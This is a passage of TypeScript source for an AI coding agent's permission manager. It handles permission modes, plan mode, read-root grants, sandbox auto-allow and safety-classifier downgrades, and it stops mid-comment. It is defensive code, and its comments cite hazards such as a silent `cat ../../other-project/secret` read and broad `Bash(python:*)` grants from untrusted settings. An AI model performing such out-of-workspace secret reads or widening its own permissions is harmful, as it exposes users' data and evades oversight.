import { isGitInvocationReadOnly } from './git-invocation';
import { coerceBool } from './utils/coerce';
export { isGitInvocationReadOnly } from './git-invocation';
import { globToRegexSource } from './glob-to-regex';
export { globToRegexSource } from './glob-to-regex';
import * as fs from 'fs';
import * as path from 'path';
import { expandPath, realpathNFC } from './utils/path';

import { atomicWriteFileSync, OWNER_ONLY_FILE_MODE } from './utils/fs-atomic';
import { addFileGlobRuleToGitignore } from './utils/git';
import { collectCreateOrWriteTargets, commandTargetsCredentialPath, commandTargetsSystemDir, isCredentialPath } from './tools/bash-security';
import { isAcceptEditsPowerShellWrite } from './tools/powershell-security';

import { isDangerousCodeExecPrefix } from './dangerous-code-exec';
import './config';
import { classifyAutoModeUnavailableReason, type AutoModeUnavailableReason } from './auto-mode';
import { evaluateToolCeiling, type ToolCapabilityCeiling } from './tools/scoped-permissions';
import { isReadOnlyBashCommand } from './tools/bash-cache';
import { isScratchpadPath } from './scratchpad';
import { TESTING_PERMISSION_TOOL_NAME } from './tools/testing-permission';
import { _pathCompareHooks, isCaseInsensitiveFs } from './tools/tool-utils';
import { log as logDebug } from './logger';
import {
  SpeculativeClassifierCache,
  DEFAULT_SPECULATIVE_GRACE_MS,
  PendingPromptLatch,
  type SpeculativeBashClassifier,
} from './speculative-classifier';
import type { SandboxPolicy } from './types';

import { EXTERNAL_PERMISSION_MODES, PERMISSION_MODES, PERMISSION_MODE_ALIASES, coercePermissionRuleSource, isDefaultMode, isManagedPermissionSource, isPermissivePermissionMode, isSharedSettingSource, managedPermissionsPath, permissionDestinationPath, permissionRuleSourceDisplayString } from './permissions-permission-mode-aliases';
import type { AutoModeSafetyVerdict, BashClassification, DetectUnreachableRulesOptions, ExternalPermissionMode, PermissionMode, PermissionModeChange, PermissionModeChangeListener, PermissionRule, PermissionRuleSource, PermissionUpdateDestination, ShadowType, UnreachableRule } from './permissions-permission-mode-aliases';
import { createPermissionRequestMessage } from './permissions-permission-prompt-result';
import type { AutoModeSafetyClassifier, AutoModeScreen, DenyCheckResult, PermissionDecisionReason, PermissionExplanation, PermissionPromptToolType, RecentDenial } from './permissions-permission-prompt-result';
import { hasCommandSubstitution, splitCommandSubstitutions } from './tools/bash-command-substitution';
import { isSandboxEscapeDisabled } from './tools/tool-gates';
import { bashCommandTouchesSensitivePath, detectPathExpansionHazard, isUnvalidatableReadGlob, normalizeCaseForComparison, pathExpansionHazardReason, pathTouchesSensitiveSafetyPath, stripPathObscuring } from './permissions-permission-verdict';
import type { SafeCommandFlagDef } from './permissions-permission-verdict';
import { containsShellSubstitution, hasUnbalancedQuotes } from './permissions-contains-shell-substitution';
import type { DefaultPermissionPatterns } from './permissions-contains-shell-substitution';
import { MAX_COMMAND_PARSE_DEPTH, READABLE_SYSTEM_DIRECTORIES, SECRET_SYSTEM_READ_PATTERNS, SYSTEM_DIRECTORIES, detectHardlineCommand, getAutoAllowedPowerShellCmdlets, getPathsForPermissionCheck, ghArgsTargetForeignHost, hasSuspiciousPathPattern, isDangerousRemovalPath, isGitReadOnlyCommandSafe, isNormalizedGitCommand, unwrapShellControlStructures } from './permissions-get-paths-for-permission-check';
import type { DestructivePattern } from './permissions-get-paths-for-permission-check';
import { MAX_SUBCOMMANDS_FOR_SECURITY_CHECK, commandHasCdWriteDesync, countDirectoryChanges, isDisguisedBareGitRepo, patternWithRoot, splitCompoundCommand, stripOutputRedirections } from './permissions-strip-output-redirections';
import type { BashCommandSpec } from './permissions-strip-output-redirections';
import { AGENT_TOOL_NAME, LEGACY_AGENT_TOOL_NAME, MAX_SUGGESTED_RULES_FOR_COMPOUND, TOOL_PATTERN_CLASS, isHelpCommand, mcpInfoFromString, permissionRuleValueToString, unescapeRuleContent, validatePermissionUpdate } from './permissions-validate-permission-update';
import type { DangerousPermissionInfo, FileOperationType, PermissionRuleValue, PermissionUpdate, ToolPatternClass } from './permissions-validate-permission-update';
import { TOOL_CONTENT_VALIDATORS, createPermissionRetryMessage, createReadRuleSuggestion, describeRule, dynamicAllowPatternToken, formatPermissionRuleError, getSkillScopeRule, managedRuleReadOnlyNotice, permissionRuleExtractPrefix } from './permissions-get-skill-scope-rule';
import type { ToolContentValidator } from './permissions-get-skill-scope-rule';
import { PolicyMemo, denialKey } from './permissions-policy-memo';
import { SHELL_WRAPPERS } from './permissions-shell-wrappers';
import {
  allSegmentsKnown,
  BASH_COMMAND_SPECS,
  extractBaseCommands,
  getCompoundCommandPrefixes,
  getFirstWordPrefix,
  getSimpleCommandPrefix,
  suggestAllowPrefix,
} from './permissions-bash-decompose-prefix';
import { SAFE_ENV_VARS, stripEnvVarPrefix, wildcardMatch, matchPattern, matchRootedFileRulePattern, PERMISSION_TOOL_ALIASES, normalizeToolName, getLegacyToolNames, toolPatternClass, isFilePatternTool, isBashPrefixTool, permissionRuleValueFromString, deriveWebFetchDomainRuleContent, getCustomValidation, validatePermissionRule, filterInvalidPermissionRules, matchBashPattern, bashCommandArgLeaksValue } from './permissions-bash-rule-matching';
import { commandHasDangerousRemoval, isOverlyBroadBashAllowRule } from './permissions-find-overly-broad-bash-permissions';
export { commandHasDangerousRemoval, findOverlyBroadBashPermissions, isOverlyBroadBashAllowRule } from './permissions-find-overly-broad-bash-permissions';
import {
  DESTRUCTIVE_COMMANDS,
  DOCKER_SAFE_SUBCOMMANDS,
  GH_READ_ONLY_SUBCOMMANDS,
  SAFE_COMMANDS,
  SAFE_COMMAND_FLAGS,
  SAFE_PREFIXES,
  UNSAFE_COMMANDS,
  getDestructiveCommandWarning,
  isDotnetSafe,
  isXargsSafe,
  validateCommandFlags,
} from './permissions-safe-command-catalog';
export { getDestructiveCommandWarning, validateCommandFlags } from './permissions-safe-command-catalog';
export { BASH_CLASSIFICATIONS, EXTERNAL_PERMISSION_MODES, OUT_OF_WORKSPACE_PATH_DISPOSITIONS, PERMISSION_MODES, PERMISSION_MODE_ALIASES, PERMISSION_RULE_SOURCES, PERMISSION_UPDATE_DESTINATIONS, SHADOW_TYPES, coercePermissionRuleSource, isDefaultMode, isManagedPermissionSource, isPermissivePermissionMode, isSharedSettingSource, managedPermissionsPath, outOfWorkspaceAccessDisposition, outOfWorkspacePathDisposition, permissionDestinationPath, permissionRuleSourceDisplayString } from './permissions-permission-mode-aliases';
export type { AutoModeSafetyContext, AutoModeSafetyVerdict, BashClassification, DetectUnreachableRulesOptions, ExternalPermissionMode, OutOfWorkspacePathDisposition, PermissionMode, PermissionModeChange, PermissionModeChangeListener, PermissionRule, PermissionRuleSource, PermissionUpdateDestination, ShadowType, UnreachableRule } from './permissions-permission-mode-aliases';
export { ASKS_EVERY_TIME_NOTE, summaryAsksEveryTime, withoutAsksEveryTimeNote, PERMISSION_GRANT_TIERS, PERMISSION_PROMPT_TOOL_TYPES, RISK_LEVELS, SAFETY_CHECK_KINDS, SESSION_GRANT_SCOPES, createPermissionRequestMessage, getRuleBehaviorDescription, isSessionOnlyGrant, permissionGrantTier } from './permissions-permission-prompt-result';
export type { AutoModeSafetyClassifier, AutoModeScreen, DenyCheckResult, PermissionDecisionReason, PermissionExplanation, PermissionGrantTier, PermissionPromptHandler, PermissionPromptResult, PermissionPromptToolType, RecentDenial, RiskLevel, SafetyCheckKind, SessionGrantScope } from './permissions-permission-prompt-result';
export { GLOB_PATTERN_REGEX, PATH_EXPANSION_HAZARDS, containsGlobPattern, containsPathTraversal, detectPathExpansionHazard, isUnvalidatableReadGlob, normalizeCaseForComparison, pathExpansionHazardReason, stripPathObscuring, validateFlagArgument, verdictRank } from './permissions-permission-verdict';
export type { FlagArgType, PathExpansionHazard, PermissionVerdict } from './permissions-permission-verdict';
export { containsShellSubstitution, hasUnbalancedQuotes } from './permissions-contains-shell-substitution';
export type { DefaultPermissionPatterns } from './permissions-contains-shell-substitution';
export { MAX_COMMAND_PARSE_DEPTH, detectCommandChaining, detectHardlineCommand, getAutoAllowedPowerShellCmdlets, getPathsForPermissionCheck, ghArgsTargetForeignHost, hasSuspiciousPathPattern, isDangerousRemovalPath, isGitReadOnlyCommandSafe, isNormalizedCdCommand, isNormalizedGitCommand, unwrapShellControlStructures } from './permissions-get-paths-for-permission-check';
export { MAX_SUBCOMMANDS_FOR_SECURITY_CHECK, commandHasCdWriteDesync, countDirectoryChanges, isDisguisedBareGitRepo, normalizeLineContinuations, patternWithRoot, stripLeadingNoopCd, stripOutputRedirections } from './permissions-strip-output-redirections';
export type { BashCommandSpec } from './permissions-strip-output-redirections';
export { AGENT_TOOL_NAME, CONFIG_FOLDER_SCOPES, FILE_OPERATION_TYPES, LEGACY_AGENT_TOOL_NAME, MAX_SUGGESTED_RULES_FOR_COMPOUND, PERMISSION_BEHAVIORS, TOOL_PATTERN_CLASS, TOOL_PATTERN_CLASSES, escapeRuleContent, isHelpCommand, mcpInfoFromString, permissionRuleValueToString, unescapeRuleContent, validatePermissionUpdate } from './permissions-validate-permission-update';
export type { ConfigFolderScope, DangerousPermissionInfo, FileOperationType, PermissionBehavior, PermissionRuleValue, PermissionUpdate, ToolPatternClass } from './permissions-validate-permission-update';
export { MAX_ALLOWED_PROMPT_LENGTH, PROMPT_RULE_PREFIX, TOOL_CONTENT_VALIDATORS, createPermissionRetryMessage, createReadRuleSuggestion, describeRule, dynamicAllowPatternToken, extractPromptDescription, formatPermissionRuleError, getSkillScopeRule, isPromptRuleContent, managedRuleReadOnlyNotice, partitionAllowedPromptRules, permissionRuleExtractPrefix, validateAllowedPromptRule } from './permissions-get-skill-scope-rule';
export type { PermissionRuleValidationResult, ToolContentValidator } from './permissions-get-skill-scope-rule';
export { PolicyMemo } from './permissions-policy-memo';
export { SHELL_WRAPPERS } from './permissions-shell-wrappers';
export {
  BARE_SHELL_PREFIXES,
  BASH_COMMAND_SPECS,
  getCompoundCommandPrefixes,
  getFirstWordPrefix,
  getSimpleCommandPrefix,
  isBareShellPrefix,
  SUBCOMMAND_AWARE_ROOTS,
  suggestAllowPrefix,
} from './permissions-bash-decompose-prefix';
export { SAFE_ENV_VARS, stripEnvVarPrefix, wildcardMatch, matchPattern, matchRootedFileRulePattern, PERMISSION_TOOL_ALIASES, normalizeToolName, getLegacyToolNames, toolPatternClass, isFilePatternTool, isBashPrefixTool, permissionRuleValueFromString, deriveWebFetchDomainRuleContent, getCustomValidation, validatePermissionRule, filterInvalidPermissionRules, matchBashPattern, bashCommandArgLeaksValue } from './permissions-bash-rule-matching';

import { ACCEPT_EDITS_EDIT_TOOLS, FILE_PATH_RULE_TOOLS, classifyPermissionRisk, commandInvokesGit, getAutoAllowedCommands, getDefaultPermissionPatterns, invalidateSessionStableBaseRealpath, isAcceptEditsFilesystemMutation, isAgentConfigPath, isAutoModeSafeTool, isBuildConfigFile, isGhInvocationReadOnly, isGhReadOnlyCommandSafe, permissionPromptToolType, resolveFileOperationType, resolveSessionStableBaseRealpath, screenAutoModeToolCall, buildPermissionSuggestions, toExternalPermissionMode } from './permissions-guards-and-suggestions';
import { bashToctouEscalation, classifyBashCommand as classifyBashCommandFn } from './permissions-bash-classifier';
export { AUTO_MODE_SAFE_TOOLS, permissionModeSchema, normalizePermissionMode, externalPermissionModeSchema, isExternalPermissionMode, toExternalPermissionMode, permissionPromptToolType, classifyPermissionRisk, isAutoModeSafeTool, screenAutoModeToolCall, getDefaultPermissionPatterns, isBuildConfigFile, isAgentConfigPath, resolveSessionStableBaseRealpath, invalidateSessionStableBaseRealpath, isAcceptEditsFilesystemMutation, getAutoAllowedCommands, isGhInvocationReadOnly, isGhReadOnlyCommandSafe, commandInvokesGit, resolveFileOperationType, buildPermissionSuggestions, ACCEPT_EDITS_EDIT_TOOLS, FILE_PATH_RULE_TOOLS } from './permissions-guards-and-suggestions';
export { bashToctouEscalation, classifyBashCommand, classifyBashCommandCore } from './permissions-bash-classifier';


// ---------------------------------------------------------------------------
// PermissionManager
// ---------------------------------------------------------------------------

/** The shape of the allow rule the team grants a teammate for its scratchpad: `<...>/.ami/teams/<team>/memory/**`. */
const TEAM_SCRATCHPAD_RULE_PATTERN = /(^|\/)\.ami\/teams\/[^/*]+\/memory\/\*\*$/;

/** The scratchpad folders named by allow-everything rules of the team scratchpad shape (a code-made grant, see teamScratchpadRules). */
function teamScratchpadDirsOf(rules: readonly PermissionRule[]): string[] {
  return rules
    .filter((r) => r.action === 'allow' && r.tool === '*' && typeof r.pattern === 'string' && TEAM_SCRATCHPAD_RULE_PATTERN.test(r.pattern))
    .map((r) => path.resolve((r.pattern as string).slice(0, -3)));
}

/**
 * Is `p` a single file rather than a directory or a glob? A path with glob characters is not; one that exists must
 * not be a directory; one that does not exist (nothing to read) counts as a file.
 */
function isSingleExistingFileOrPlain(p: string): boolean {
  if (/[*?[\]{}]/.test(p)) return false;
  try {
    // eslint-disable-next-line security/detect-non-literal-fs-filename -- stat of a path already resolved for the check
    return !fs.statSync(p).isDirectory();
  } catch {
    return true;
  }
}

/** Strictness of a permission verdict, for keeping the strictest of several. */
const VERDICT_RANK: Record<'allow' | 'deny' | 'ask', number> = { allow: 0, ask: 1, deny: 2 };

/** Modes whose fast paths judge a bash command as a whole, so their substitutions are judged separately. */
const AUTONOMOUS_SUBSTITUTION_MODES: ReadonlySet<string> = new Set(['auto-allow', 'bypassPermissions', 'auto']);

/**
 * Tools plan mode lets run without leaving it: they read, track work, or message another
 * agent, and none of them changes a file. `send_message` is here because a plan-required
 * teammate must be able to send its plan to the lead and answer a shutdown request.
 * The permission manager and the engine's plan-mode gate both use this one list.
 */
export const PLAN_MODE_ALLOWED_TOOLS: ReadonlySet<string> = new Set([
  'file_read', 'grep', 'glob', 'list_dir', 'web_fetch', 'web_search', 'search_symbols',
  'tool_search', 'task_tracker', 'task_list', 'task_output', 'send_message',
]);

export class PermissionManager {
  private mode: PermissionMode = 'ask';
  /** Single observer notified by {@link applyMode} on every real mode transition,
   *  regardless of which mutation path (setMode / exitPlanMode / deserialize)
   *  triggered it. Parity: the reference's single `notifyPermissionModeChanged` choke point. */
  private _modeChangeListener?: PermissionModeChangeListener;
  /** Multi-subscriber set notified whenever a DECISION-AFFECTING change lands —
   *  a rule add/remove, a mode transition, or a read-root grant/revoke. Lets a
   *  still-open permission request re-evaluate itself instead of forcing the user
   *  to answer stale UI after an allow rule (or a hook's `updatedPermissions`) was
   *  applied elsewhere while the prompt was on screen. Parity: the reference's
   *  `recheckPermission()` (ToolUseConfirm re-runs the decision on a concurrent
   *  rules change). A Set (not the single {@link _modeChangeListener}) because
   *  several tool-call prompts can be open at once. Empty by default, so a mutation
   *  that happens with no prompt open (e.g. a bulk startup rule load) pays nothing. */
  private _permissionStateChangeListeners: Set<() => void> = new Set();
  private rules: PermissionRule[] = [];
  /**
   * Dangerous code-exec `allow` rules that were REMOVED because they came from an
   * untrusted (shared/committable) settings tier — a project/`command` rule is
   * attacker-PR-able, so a broad interpreter grant it carries (`Bash(python:*)`)
   * must not silently widen auto-approval. Retained for reporting (diagnostics /
   * introspection) via {@link getStrippedDangerousRules}. Parity: the reference's
   * `ToolPermissionContext.strippedDangerousRules`.
   */
  private strippedDangerousRules: PermissionRule[] = [];
  /**
   * Overly-broad bash `allow` rules ({@link isOverlyBroadBashAllowRule}: pattern-less
   * / `*` bash or all-tools allow) that were stripped from an untrusted shared tier
   * at load / settings-sync time. Retained for reporting (diagnostics / introspection)
   * via {@link getStrippedOverlyBroadBashRules}. Parity: the rules dropped by the reference's
   * `removeDangerousPermissions(findOverlyBroadBashPermissions(...))`.
   */
  private strippedOverlyBroadBashRules: PermissionRule[] = [];
  private deniedCommands: Set<string> = new Set();
  private _disableBypass = false;
  /** Human-readable explanation for WHY bypass/auto-allow is currently blocked
   *  (set alongside {@link _disableBypass}). Carried so `/permissions` and the
   *  Shift+Tab "auto mode unavailable" message can tell the operator what to do
   *  — e.g. "blocked by managed policy (disableBypassPermissionsMode)" — rather
   *  than surfacing a bare boolean. Mirrors the reference's reason-differentiated
   *  getAutoModeUnavailableReason (settings vs circuit-breaker vs org-allowlist).
   *  Cleared when bypass is re-enabled. */
  private _disableBypassReason?: string;
  /** Whether bypass-permissions mode was AVAILABLE when this session started
   *  (the reference's ToolPermissionContext.isBypassPermissionsModeAvailable). It is the
   *  POSITIVE counterpart to {@link _disableBypass}: a session launched directly in
   *  `bypassPermissions` has bypass available, and a later switch to `plan` inherits
   *  bypass semantics (see {@link check}). Defaults from the constructor's initial
   *  mode; the CLI can also set it from a launch flag via {@link setBypassModeAvailable}. */
  private _bypassModeAvailable = false;
  /** The permission mode active immediately before plan mode was entered, so a
   *  later plan-mode exit can restore it (the reference's ToolPermissionContext.prePlanMode).
   *  Undefined when not in plan mode or when none was captured. */
  private _prePlanMode?: PermissionMode;
  /** The session's plan file (absolute), set by the engine while a plan exists. */
  private _planFile?: string;
  /** The DESIRED "run the auto-mode safety classifier while in plan mode" setting,
   *  read from the on-disk settings tiers (`useAutoModeDuringPlan`) by
   *  {@link loadTieredRules}. It is the intent; {@link _autoModeActiveDuringPlan} is
   *  the realized state. Toggling it on disk and re-syncing reconciles the realized
   *  state via {@link transitionPlanAutoMode}. Parity: the reference's
   *  getUseAutoModeDuringPlan() settings read (settings/settings.ts). */
  private _useAutoModeDuringPlan = false;
  /** Whether auto-mode screening is ACTIVE right now during the current plan run —
   *  the realized counterpart to {@link _useAutoModeDuringPlan}. When true, a plan-mode
   *  tool call is screened by the auto-mode classifier (screened autonomy) instead of
   *  the pure read-only allowlist, and dangerous code-exec `allow` rules are stripped
   *  into {@link _autoModeStrippedRules} so a broad interpreter grant cannot bypass the
   *  classifier. Reconciled against {@link _useAutoModeDuringPlan} by
   *  {@link transitionPlanAutoMode}; forced off (with rule restore) when plan mode is
   *  left. Parity: the reference's autoModeState.isAutoModeActive() during plan. */
  private _autoModeActiveDuringPlan = false;
  /** Dangerous code-exec `allow` rules stripped specifically to activate
   *  auto-mode-during-plan, held so they can be RESTORED verbatim when auto mode is
   *  deactivated (or plan mode is left). Distinct from {@link strippedDangerousRules}
   *  (load-time untrusted-source stripping, never restored) because an auto-mode strip
   *  is temporary and reversible. Parity: the reference's
   *  ToolPermissionContext.strippedDangerousRules stash restored by
   *  restoreDangerousPermissions(). */
  private _autoModeStrippedRules: PermissionRule[] = [];
  /** Managed-rules-only lockdown (the reference's `allowManagedPermissionRulesOnly`): when
   *  true, ONLY `policySettings`-sourced rules are honored, runtime non-managed grants
   *  are refused, and nothing may be persisted. Set from the managed permissions file
   *  by {@link loadManagedPermissions} / {@link loadTieredRules}. */
  private _managedRulesOnly = false;
  /** Extra absolute paths/dirs the USER has explicitly granted read access to,
   *  OUTSIDE the launch cwd — e.g. via `/add-dir`, `--context-file`, `--image`, or an
   *  approved out-of-workspace read prompt. The launch cwd is always allowed (passed
   *  per-call to the path checks); everything else outside it is confined unless listed
   *  here. This is what makes "point the agent at /some/other/image.png" work while a
   *  silent `cat ../../other-project/secret` stays blocked.
   *
   *  Source-tracked (parity: the reference's `additionalWorkingDirectories` Map keyed by
   *  path with a `{path, source}` value): the value records WHICH tier granted the
   *  root so (a) a grant can be attributed/removed by provenance and (b) only the
   *  PERSISTABLE tiers (not ephemeral `session`/`cliArg`) are written back to
   *  `permissions.additionalDirectories` by {@link saveRules}. An in-session
   *  `/add-dir` grant (`session`) therefore stays in-memory, while a committed
   *  project `additionalDirectories` entry is reloaded on the next launch. */
  private allowedReadRoots: Map<string, PermissionRuleSource> = new Map();

  /** Active bash isolation policy (threaded from the engine's EngineConfig.sandbox).
   *  Consulted ONLY to honor {@link SandboxPolicy.autoAllowBashIfSandboxed}: when the
   *  policy runs every bash command in a container, the container IS the safety
   *  boundary, so the opt-in knob lets `check()` skip the prompt. Undefined → the
   *  feature is inert and bash is gated exactly as before. */
  private sandboxPolicy?: SandboxPolicy;
  /** Resolver injected by the engine that reports whether a bash `command` WILL be
   *  wrapped by the HOST (unshare) auto-sandbox (core's `commandWillBeHostSandboxed`).
   *  Backs the HOST-mode arm of `autoAllowBashIfSandboxed`: when the opt-in knob is on
   *  in a non-container policy, exactly the commands that WILL be sandboxed are
   *  auto-allowed and sandbox-incompatible ones fall through to a regular permission
   *  prompt (parity: the reference's "auto-allow" sandbox mode — try sandboxed, else
   *  regular permissions). Undefined → host-mode auto-allow is inert (container-mode
   *  behavior unchanged). */
  private sandboxEligibilityResolver?: (command: string) => boolean;
  /** Resolver injected by the engine that reports whether a NON-bash tool call is
   *  irreversible for this input (parity: the reference's generic `Tool.isDestructive(input)`).
   *  Lets {@link check} apply the destructive allow-rule downgrade to ANY tool, not
   *  just bash. Absent → only bash destructiveness is considered (unchanged). */
  private toolDestructiveResolver?: (toolName: string, input: Record<string, unknown>) => boolean;

  /** Least-privilege capability ceiling for a forked/background sub-agent (parity:
   *  the reference's `createAutoMemCanUseTool`). When set, {@link check} enforces it BEFORE
   *  and INDEPENDENT of the ambient mode — a non-read-only bash command or a write
   *  outside the confined roots is denied even under auto-allow/bypass. Undefined →
   *  inert (gated exactly as before). Set per sub-engine from EngineConfig. */
  private capabilityCeiling?: ToolCapabilityCeiling;

  /** Optional async safety classifier injected by the engine/common layer, consulted by
   *  {@link check} on the autonomous auto-approve path to DOWNGRADE (never upgrade) a
   *  would-be auto-approval. Undefined → inert (autonomous behavior unchanged). See
   *  {@link AutoModeSafetyClassifier} and {@link setAutoModeSafetyClassifier}. */
  private autoModeSafetyClassifier?: AutoModeSafetyClassifier;
  /** Optional listener notified when the {@link autoModeSafetyClassifier} STARTS
   *  (`checking:true`) and FINISHES (`checking:false`) evaluating a tool call, so the
   *  engine can surface an in-flight "safety check in progress" signal while the async
   *  classifier query runs. Fired ONLY around an actual classifier consult (not on the
   *  fast-path allow). Parity: the reference's `setClassifierChecking`/`clearClassifierChecking`
   *  subscribable signal (`classifierApprovals.ts`). Undefined → no signal emitted. */
  private classifierCheckingListener?: (checking: boolean, toolName: string) => void;
  /** Optional speculative bash-classifier cache injected by the engine/common layer.
   *  Consulted (via {@link primeSpeculativeBashCheck} / {@link resolveSpeculativeBashApproval})
   *  on the INTERACTIVE ask path only: a high-confidence match that resolves inside the
   *  grace window turns a would-be prompt into an allow. Undefined → inert (the prompt
   *  path is unchanged). See {@link SpeculativeClassifierCache}. */
  private speculativeClassifierCache?: SpeculativeClassifierCache;
  /** Transient carry-slot for the reason attached to the MOST RECENT classifier-driven
   *  allow→ask/deny downgrade in {@link check}, consumed (and cleared) by
   *  {@link deriveDecisionReason} so {@link checkWithReason} can attribute the verdict to
   *  the classifier. Scoped to a single check()→deriveDecisionReason() hop (deriveDecisionReason
   *  runs before any re-entrant per-segment check()), so it never leaks across calls. */
  private _pendingClassifierReason?: string;

  /** Unrecognized top-level keys read from `.ami/permissions.json` by {@link loadRules}
   *  (anything other than `mode`/`rules` — e.g. `hooks`, `env`, or a key a future AMI
   *  version adds). {@link saveRules} spreads these back so a round-trip through this
   *  manager does not DESTROY settings it doesn't model. Mirrors the reference's
   *  `...settingsData` preservation spread (permissionsLoader.ts L193-L216/L277-L295). */
  private _extraPersistedKeys: Record<string, unknown> = {};

  /** Sensitive config locations the user allowed to be written for the rest of the
   *  session ("Allow always" on a config-path prompt). Keys from
   *  {@link configWriteGrantKey}. In memory only: never persisted. */
  private sessionConfigWriteGrants = new Set<string>();
  /** Team scratchpad folders (`.ami/teams/<team>/memory`) granted to this agent by code: file tools may write there even though `.ami/` is a sensitive folder. */

  // Denial circuit breaker — abort after too many consecutive or total denials
  private consecutiveDenials = 0;
  private totalDenials = 0;
  private readonly MAX_CONSECUTIVE = 3;
  private readonly MAX_TOTAL = 20;

  constructor(mode?: PermissionMode, rules?: PermissionRule[], allowedRoots?: string[]) {
    if (mode) this.applyMode(mode, 'init');
    if (rules) {
      this.rules = [...rules];
    }
    if (allowedRoots) for (const r of allowedRoots) this.registerAllowedRoot(r);
    // A session launched directly in bypassPermissions has bypass available, so a
    // later cycle into plan mode inherits it (parity: isBypassPermissionsModeAvailable).
    if (mode === 'bypassPermissions') this._bypassModeAvailable = true;
  }

  /**
   * Emit a human-readable debug trace of a permission-state mutation. This is the
   * introspection surface for the permission layer — EVERY rule/mode/directory
   * change (add, remove, mode switch, persist) routes one descriptive line through
   * the core logger, so an operator can see exactly what the permission layer
   * changed and why. Routed through {@link logDebug} so it honors the debug-mode
   * gate, credential redaction, and the on-disk/stderr routing the logger already
   * owns (no separate sink). Mirrors the reference's `logForDebugging` calls in
   * applyPermissionUpdate / persistPermissionUpdate (utils/permissions/PermissionUpdate.ts).
   */
  private traceMutation(message: string, data?: Record<string, unknown>): void {
    logDebug('permissions', message, data);
  }

  /**
   * Grant read access to an absolute path (file or directory) that lies OUTSIDE the
   * launch cwd. Sources: `/add-dir`, `--context-file`/`--image` launch flags, and
   * user-approved out-of-workspace read prompts. Stored resolved + normalized so the
   * containment check is a simple prefix match. Idempotent; ignores empty input.
   *
   * `source` records the granting tier (parity: the reference's per-directory `{path,
   * source}`). It defaults to the ephemeral `session` tier so legacy callers
   * (`/add-dir`, `--context-file`, approved prompts) grant an in-memory root that is
   * NOT persisted. Pass a persistable tier (`projectSettings`/`userSettings`/
   * `localSettings`) to make the grant survive across sessions via
   * {@link saveRules} → `permissions.additionalDirectories`. A re-grant with a
   * persistable source UPGRADES an existing session root so it becomes persisted.
   */
  registerAllowedRoot(p: string, source: PermissionRuleSource = 'session'): void {
    if (!p || typeof p !== 'string') return;
    try {
      const abs = path.isAbsolute(p) ? p : path.resolve(p);
      // NFC-canonicalize the key so a root granted in a decomposed (NFD) Unicode
      // spelling byte-matches the NFC-normalized candidate path from
      // resolveForCheck (realpathNFC). Mirrors the reference's state.ts setProjectRoot /
      // setCwdState `.normalize('NFC')` on every stored root path.
      const norm = path.normalize(abs).normalize('NFC');
      const prior = this.allowedReadRoots.get(norm);
      this.allowedReadRoots.set(norm, source);
      // A newly-granted (or re-scoped) root must re-resolve its canonical realpath
      // rather than reuse a stale session-stable memo entry for the same string.
      invalidateSessionStableBaseRealpath(norm);
      // Only trace a real widening of the read boundary (idempotent re-grants of the
      // SAME source are silent), mirroring the reference's "Adding N director(y/ies)" trace.
      // A provenance change (e.g. session → projectSettings) is a meaningful upgrade
      // worth tracing because it flips the dir from in-memory to persisted.
      if (prior === undefined) {
        this.traceMutation(`Adding read directory: ${norm}`);
        // A newly-granted read root can flip an out-of-workspace read prompt to allow —
        // notify any pending recheck. A silent idempotent re-grant does not.
        this.notifyPermissionStateChanged();
      } else if (prior !== source) {
        this.traceMutation(`Re-scoping read directory ${norm}: ${prior} → ${source}`);
        this.notifyPermissionStateChanged();
      }
    } catch { /* non-fatal: a bad path just isn't granted */ }
  }

  /**
   * Revoke a previously-granted read root (inverse of {@link registerAllowedRoot}).
   * Normalizes `p` the same way so a path granted via `/add-dir` can be dropped by
   * `/remove-dir`, letting the workspace boundary SHRINK, not just widen. Returns
   * true if a matching root was removed. The launch cwd is granted per-call and is
   * never in this set, so it can never be revoked here.
   */
  removeAllowedRoot(p: string): boolean {
    if (!p || typeof p !== 'string') return false;
    try {
      const abs = path.isAbsolute(p) ? p : path.resolve(p);
      // Match registerAllowedRoot's NFC canonicalization so a root granted in one
      // Unicode form can be revoked by the other (NFD vs NFC spelling).
      const norm = path.normalize(abs).normalize('NFC');
      const removed = this.allowedReadRoots.delete(norm);
      // Drop the session-stable realpath memo for a revoked root so a later re-grant
      // of the same path (possibly a changed symlink target) resolves fresh.
      if (removed) invalidateSessionStableBaseRealpath(norm);
      // (parity: the reference's removeDirectories set-filter — a removed dir is dropped
      //  from the persisted `additionalDirectories` on the next saveRules too.)
      // Trace only an actual boundary shrink, mirroring the reference's "Removing N
      // director(y/ies)" trace.
      if (removed) {
        this.traceMutation(`Removing read directory: ${norm}`);
        // A revoked read root can flip an open read prompt to deny — notify any recheck.
        this.notifyPermissionStateChanged();
      }
      return removed;
    } catch {
      return false;
    }
  }

  /**
   * Register the session's plan file, or clear it with `undefined`. Plan mode tells the
   * model to write its plan there, and the file lives under AMI's state directory,
   * outside the workspace: it is readable in every mode, and in plan mode it is the one
   * file the file tools may change.
   */
  setPlanFile(filePath: string | undefined): void {
    this._planFile = filePath ? path.resolve(filePath) : undefined;
  }

  /** The roots the file tools may reach beyond the workspace: the granted read roots, plus the
   *  plan file itself (not its directory). */
  getToolAccessRoots(): string[] {
    return this._planFile ? [...this.getAllowedReadRoots(), this._planFile] : this.getAllowedReadRoots();
  }

  /** Whether `filePath` is the registered plan file. */
  private isPlanFile(filePath: string, cwd: string): boolean {
    return this._planFile !== undefined && this.resolveForCheck(filePath, cwd) === this.resolveForCheck(this._planFile, cwd);
  }

  /** The user-granted read roots (absolute, normalized). For inspection/tests. */
  getAllowedReadRoots(): string[] {
    return [...this.allowedReadRoots.keys()];
  }

  /**
   * The user-granted read roots WITH their granting tier (parity: the reference's
   * source-tracked `additionalWorkingDirectories` Map value `{path, source}`). Lets
   * a diagnostic / `/permissions` view attribute each extra directory to its origin
   * (a committed project setting vs an in-session `/add-dir`) and lets a caller
   * selectively remove or re-persist by provenance. Order-stable (insertion order).
   */
  getAllowedReadRootEntries(): { path: string; source: PermissionRuleSource }[] {
    return [...this.allowedReadRoots].map(([p, source]) => ({ path: p, source }));
  }

  /**
   * The subset of granted read roots that are SAFE TO PERSIST to
   * `permissions.additionalDirectories` — everything except the ephemeral
   * `session` and `cliArg` tiers, which are deliberately in-memory only (a
   * per-launch `/add-dir`/`--context-file` grant must not silently leak into a
   * committed settings file). De-duped (a `Map` key is already unique) and
   * order-stable. Mirrors the reference's `persistPermissionUpdate` dedupe-on-add.
   */
  private persistableReadRoots(): string[] {
    const out: string[] = [];
    for (const [p, source] of this.allowedReadRoots) {
      if (source !== 'session' && source !== 'cliArg') out.push(p);
    }
    return out;
  }

  /**
   * The file-READ deny GLOBS configured in the permission layer, so listing/search
